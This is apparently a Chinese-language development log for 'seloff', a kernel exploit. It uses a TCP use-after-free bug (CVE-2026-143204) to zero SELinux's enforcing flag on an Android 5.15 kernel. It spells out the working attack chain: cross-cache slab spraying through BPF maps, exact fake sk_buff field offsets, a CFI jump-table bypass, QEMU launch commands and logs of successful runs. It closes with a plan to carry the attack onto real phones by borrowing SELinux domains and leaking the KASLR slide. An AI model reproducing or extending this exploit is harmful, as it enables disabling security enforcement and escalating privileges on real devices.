# SELOFF：CVE-2026-143204 → `selinux_state.enforcing` 1→0

> 状态（2026-12-29）：**QEMU 已打通**，真 `Image`（`5.15.149-android13-8-gc3acd08bd6a7`）+ 真合并策略下
> `enforcing` 由 `1` 变 `0`，6 次独立运行全部复现（含 KASLR 开启的一次）。
> **真机未验**：当前 root 通道落在 `u:r:shell:s0`，三个门禁在 shell 域都不成立（§4）。
> 本文件只写有日志 / 反汇编 / CIL 原文的事实。

工具：`exploit/seloff/seloff.c`（`--check` 只读自检 / `--go` 执行）。

---

## 1. 链

```
CVE-2026-143204  TCP listener/connected 角色切换 UAF
        ↓  悬垂 sk_buff 留在乱序队列（ROOT_GATE=1）
跨 cache 接管：fclone slab 页 → buddy → kmalloc-cg-512（bpf map 元素）
        ↓  fake sk_buff 落在 512B 对象 +232
kfree_skb → skb_release_head_state → skb->destructor(skb)
        ↓  destructor = CFI 跳转表第 10 项 = sock_rmem_free
atomic_sub(skb->truesize, &sk->sk_rmem_alloc)
        ↓  sk = selinux_state - 0x140, truesize = 1
selinux_state.enforcing: 1 → 0
```

### 1.1 destructor 调用点是「表内索引」，不是逐项类型校验

```sh
aarch64-linux-gnu-objdump -D -b binary -m aarch64 --start-address=0x12bee20 --stop-address=0x12bee44 Image
```
```text
12bee20: ldr  x20, [x19, #96]        ; destructor
12bee24: adrp x8, 0x17b7000
12bee28: add  x8, x8, #0xa50         ; 表基址 0x17b7a50
12bee2c: sub  x8, x20, x8
12bee30: ror  x8, x8, #3             ; (ptr - base) >> 3
12bee34: cmp  x8, #0x25              ; 37 项
12bee38: b.cs 0x12bef14              ; 越界 → brk #0x800
12bee40: blr  x20
```

所以只需让 `destructor` 指向表里任一项。表项是 `bti c; b <func>` 存根，第 10 项（索引 10）跳 `sock_rmem_free`：

```sh
aarch64-linux-gnu-objdump -D -b binary -m aarch64 --start-address=0x17b7aa0 --stop-address=0x17b7ab0 Image
aarch64-linux-gnu-objdump -D -b binary -m aarch64 --start-address=0x12bcf4c --stop-address=0x12bcf94 Image
```
```text
17b7aa0: bti c ; b 0x12bcf4c            ; 表项 #10 → sock_rmem_free

12bcf50: ldr  x9, [x0, #24]             ; sk   = skb->sk (+0x18)
12bcf54: ldr  w8, [x0, #216]            ; truesize = skb->truesize (+0xd8)
12bcf58: add  x9, x9, #0x140            ; &sk->sk_rmem_alloc (sock+0x140)
12bcf7c: ldxr w10, [x9] ; sub w10, w10, w8 ; stxr w11, w10, [x9]   ; atomic_sub(truesize)
```

### 1.2 fake sk_buff 字段（512B 对象内 +232）

| 偏移 | 值 | 说明 |
|---|---|---|
| `+0x18` `sk` | `selinux_state - 0x140` | 让 `sk + 0x140` 落在 `enforcing` |
| `+0x60` `destructor` | `sock_rmem_free.cfi_jt`（表项 #10） | 过 `cmp x8,#0x25` |
| `+0x7e` `fclone` | `2 << 2`（`SKB_FCLONE_CLONE`） | 走 clone 释放分支 |
| `+0xd8` `truesize` | 1 | 每次减 1 |
| `+0xdc` `users` | 1 | |
| `+0xe8` `fclone_ref` | 1 | 否则 `skb_fclone_busy` 提前返回 |

`selinux_state` 首字是 `enforcing|checkreqprot|initialized` 三个 bool，实测 `0b101=5`；
减 1 后 `0b100=4`：**`enforcing=0` 且 `initialized` 保持 1**，同字其它字段不被破坏。

### 1.3 跨 cache 接管

Q10 的阻断是 `skbuff_fclone_cache` 与 `kmalloc-512` 为独立 cache。解法是跨 cache 复用整页：

1. `echo 1 > /sys/kernel/slab/{skbuff_fclone_cache,kmalloc-cg-512,kmalloc-512}/cpu_partial`
2. 1648 组 guard pair（`arm_guards`/`drain_guards`）腾空 slab 页
3. 命中 `ROOT_GATE=1` 后按 CPU 轮换 `churn(arm 448 + drain 448)` 把 fclone 页刷回 buddy，
   随即在该 CPU 用 `BPF_MAP_UPDATE_ELEM` 喷 `kmalloc-cg-512` 元素（`key 8 + hdr 48 + value 456 = 512B`）
4. `connect(vfd, AF_UNSPEC)` → `tcp_disconnect` 清悬垂 RB 树 → `kfree_skb` → destructor

跨 cache 成功的直接内核证据：

```text
cache_from_obj: Wrong slab cache. skbuff_fclone_cache but object is from kmalloc-cg-512
WARNING: CPU: 0 PID: 97 at mm/slab.h:503 kmem_cache_free+0x324/0x4c4
 kfree_skb+0x8c → tcp_disconnect+0x174 → __inet_stream_connect+0x130 → __sys_connect
```

只 WARN 不 panic（`tainted=512 = TAINT_WARN`），`atomic_sub` 照常执行。

### 1.4 两条负结果（都留下日志）

| 尝试 | 结果 | 原因 |
|---|---|---|
| `--no-cpup`（不写 cpu_partial，用 bpf 喷） | `qemu-seloff-nocpup.log`：**panic** | fclone 页没回 buddy（`after-spray` 仍 `2112/2192(137)`），悬垂 skb 没被接管 → `kfree_skb` 读到垃圾 |
| `--spray=skb`（unix dgram 的 1024B skb data，payload 704B 可控） | `qemu-seloff-skb.log`：**panic** | 悬垂指针按 512 对齐，1024B 对象里一半槽位落在 `+744`（`skb_shared_info`，内核写、不可控）。该后端已从代码删除 |

→ 这两条把「真机为什么难」说清楚了：**cpu_partial 可写**是当前链的硬前置，见 §4。

---

## 2. 地址解析与 KASLR

`seloff` 默认从 `/proc/kallsyms` 取 `selinux_state` 与 `sock_rmem_free.cfi_jt`；取不到时可用
`--slide=`（两条地址同加一个 slide，nokaslr 基线常量在源码里）或 `--state=` / `--destr=` 显式给。

KASLR 开启时实测（去掉 `nokaslr`）：

```text
SELOFF CHECK kallsyms selinux_state=0xffffffec39343370 sock_rmem_free.cfi_jt=0xffffffec377b7aa0
SELOFF addr selinux_state=0xffffffec39343370 destructor=0xffffffec377b7aa0 spray=bpf
WATCH enforce=0 at iter=155769
=== POST enforce=0 ===
```

两个符号的差都是 `0x2c2e000000`（2MB 对齐），互为校验。
**但这依赖 `/proc/kallsyms` 可读**：shell 域没有 `CAP_SYSLOG`，真机需另找 slide
（诊断报告 §4.2 记录 `perf_event_paranoid=-1` 时 `simpleperf` 能采到内核 IP）。

---

## 3. QEMU 复现

```sh
# initramfs: mount proc/sysfs/securityfs/selinuxfs; ip link set lo up
#            /bin/seloff --check ; /bin/seloff --go --policy=/sepolicy_bypass --attempts=16 --delay-us=8
timeout 120 qemu-system-aarch64 -machine virt -cpu cortex-a72 -smp 4 -m 1024 -nodefaults -display none \
  -kernel Image -initrd it.cpio.gz -no-reboot -serial file:qemu-seloff2.log \
  -append "console=ttyAMA0 panic=-1 kptr_restrict=0 nokaslr"
```

| 日志 | KASLR | `ROOT_GATE` | 翻转观测 | `after_enforce` | `tainted` |
|---|---|---|---|---|---|
| `qemu-final19.log` | 关 | 1 | `WATCH enforce=0 at iter=167108` | 0 | 512 |
| `qemu-final20.log` | 关 | 1 | `iter=164937` | 0 | 512 |
| `qemu-final21.log` | 关 | 1 | `iter=160655` | 0 | 512 |
| `qemu-seloff1.log` | 关 | 1 | `iter=166356` | 0 | 512 |
| `qemu-seloff2.log` | 关 | 1 | `iter=167351` | 0 | 512 |
| `qemu-seloff-kaslr.log` | **开** | 1 | `iter=155769` | 0 | 512 |

翻转后功能校验（`qemu-final21.log` 的 `post_check`）：`socket/bpf(MAP_CREATE)/add_key/open(/selinux/load)`
全部由 `errno=13` 变 `0`，同进程 AVC 记录标 `permissive=1`。

---

## 4. 真机门禁（在 `u:r:shell:s0` 下三条都不成立）

`seloff --check` 就是为这三条写的自检；App 侧只在三条全过时才允许 `--go`。

| 门禁 | `--check` 判据 | 合并策略 / 实测依据 |
|---|---|---|
| `bpf(MAP_CREATE)` | `bpf(MAP_CREATE)=ok` | `plat_sepolicy.cil:20026 (neverallow base_typeattr_633 base_typeattr_209 (bpf (map_create ...)))`，`base_typeattr_633 = (and (domain) (not (bpfdomain)))` → **任何非 bpfdomain 都不可有**；shell 不在 bpfdomain |
| `/sys/kernel/slab/<cache>/cpu_partial` 可写 | 三行 `write=1 errno=0` | `plat_pub_versioned.cil:11236 (allow shell_33_0 sysfs_33_0 (dir (ioctl read getattr lock open watch watch_reads search)))` → **只读**；且 shell 无 `capability` allow |
| `kallsyms` 可解出地址 | `kallsyms selinux_state=0x...` | shell 无 `CAP_SYSLOG`；`kptr_restrict` 需真机读 |

```sh
# 复现上面三条（在解出来的 CIL 目录里）
grep -n "^(allow shell.*sysfs" *.cil
grep -n "neverallow.*(bpf (map_create" plat_sepolicy.cil
grep -n "^(allow shell self (capability" *.cil     # 无输出
```

---

## 5. 下一步（按顺序，不要再猜）

1. 真机跑一次 `seloff --check`（**只读**），把三条的实际输出贴进 issue；这决定走哪条：
   - 若 `bpf` 可写 → 说明存在 bpfdomain 借域，直接接本链；
   - 若 `cpu_partial` 可写 → 需要 init 域或带 sys_admin 的域承载；
   - 若 `kallsyms` 可读 → KASLR 已解决。
2. **借域承载**（issue #5 的思路）：把 `seloff` 放到一个同时具备「sysfs 写 + bpf/key」的域执行。
   `init` 有 `key` 权限（`plat_sepolicy.cil:12828 (allow init init (key (write search setattr)))`）
   但没有 `bpf`、也没有 sysfs 写 → 需要 `typetransition` 到更合适的域，先只读验证可达性。
3. **去掉 cpu_partial 依赖**：本轮 `--no-cpup` 已证明不写就 panic。方向是纯 churn 把空 slab 顶出
   `min_partial`（`/proc/sys/vm/` 无关，靠分配/释放量），或在 shell 域找等价的页回收手段。
4. **slide 来源**：`perf_event_paranoid=-1` 采内核 IP 算 slide（诊断报告已实测能采到）。

---

## 6. 与既有结论的关系

* 本文**不推翻** issue #2：运行时写 `/sys/fs/selinux/enforce` 仍然不可能（策略层 `neverallow` 未变）。
  本链是**直接改 `selinux_state.enforcing` 内存**，正是 issue #2 更正后留下的那条路。
* 与 PR #1（`load_policy`）无关：`exploit/load_policy.S` / `payload_v7.S` 的 Tier-1/Tier-2 前提仍不成立。
* 判据用 issue #6 的 A1/A2：翻转后 `AVC permissive=1` + 真动作（`socket`/`open`/`add_key`）放行，
  不以 `getenforce` 单独为据（不过 enforcing=0 时 `getenforce` 也会显示 `Permissive`）。
